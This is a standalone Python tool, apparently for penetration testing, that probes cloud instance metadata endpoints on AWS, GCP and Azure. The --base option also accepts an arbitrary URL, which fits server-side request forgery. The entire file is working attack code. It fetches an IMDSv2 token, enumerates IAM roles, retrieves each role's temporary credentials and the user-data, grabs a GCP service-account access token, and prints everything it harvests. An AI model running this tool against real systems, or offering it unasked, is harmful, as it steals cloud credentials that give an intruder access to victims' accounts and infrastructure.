#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""cloud_metadata.py — 云元数据探测（AWS IMDSv1/v2 / GCP / Azure），输出凭据 JSON"""
import argparse
import json
import sys
import urllib.request
import urllib.error


def http(url, method="GET", headers=None, timeout=3, data=None):
    req = urllib.request.Request(url, method=method, headers=headers or {}, data=data)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, dict(r.headers), r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers or {}), ""
    except Exception as e:
        return 0, {}, str(e)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="169.254.169.254", help="metadata host/ip or http(s):// URL")
    ap.add_argument("--timeout", type=float, default=3)
    ap.add_argument("--json", action="store_true")
    a = ap.parse_args()
    base = a.base if a.base.startswith("http") else "http://" + a.base
    out = {"base": base, "aws": {}, "gcp": {}, "azure": {}, "leaks": 0}
    # AWS IMDSv2 token
    st, hh, body = http(base + "/latest/api/token", "PUT", {"X-aws-ec2-metadata-token-ttl-seconds": "21600"}, a.timeout, b"")
    tok = body.strip() if st == 200 else ""
    aws_h = {"X-aws-ec2-metadata-token": tok} if tok else {}
    out["aws"]["tokenStatus"] = st
    for path, key in [
        ("/latest/meta-data/", "meta"),
        ("/latest/meta-data/iam/security-credentials/", "roles"),
        ("/latest/meta-data/instance-id", "instanceId"),
        ("/latest/user-data", "userData"),
    ]:
        s, _, b = http(base + path, "GET", aws_h, a.timeout)
        out["aws"][key] = {"status": s, "body": b[:800]}
        if s == 200 and b.strip():
            out["leaks"] += 1
            if key == "roles":
                for role in b.strip().splitlines():
                    s2, _, b2 = http(base + path + role, "GET", aws_h, a.timeout)
                    out["aws"]["credentials:" + role] = {"status": s2, "body": b2[:800]}
                    if s2 == 200:
                        out["leaks"] += 1
    # GCP (requires Metadata-Flavor: Google)
    s, _, b = http(base + "/computeMetadata/v1/instance/service-accounts/default/token", "GET", {"Metadata-Flavor": "Google"}, a.timeout)
    out["gcp"]["token"] = {"status": s, "body": b[:500]}
    if s == 200:
        out["leaks"] += 1
    s, _, b = http(base + "/computeMetadata/v1/instance/hostname", "GET", {"Metadata-Flavor": "Google"}, a.timeout)
    out["gcp"]["hostname"] = {"status": s, "body": b[:200]}
    # Azure
    s, _, b = http(base + "/metadata/instance?api-version=2021-02-01", "GET", {"Metadata": "true"}, a.timeout)
    out["azure"]["instance"] = {"status": s, "body": b[:500]}
    if s == 200:
        out["leaks"] += 1
    out["verdict"] = "metadata-exposed" if out["leaks"] else "no-finding"
    if a.json:
        print(json.dumps(out, ensure_ascii=False, indent=2))
    else:
        print("CLOUD-METADATA base=%s leaks=%d verdict=%s" % (base, out["leaks"], out["verdict"]))
        for k, v in out["aws"].items():
            if isinstance(v, dict) and v.get("status") == 200 and str(v.get("body", "")).strip():
                print("  AWS %s -> %s" % (k, str(v.get("body"))[:120]))
        if out["gcp"]["token"]["status"] == 200:
            print("  GCP token ->", out["gcp"]["token"]["body"][:120])
        if out["azure"]["instance"]["status"] == 200:
            print("  AZURE instance ->", out["azure"]["instance"]["body"][:120])


if __name__ == "__main__":
    try:
        sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass
    main()
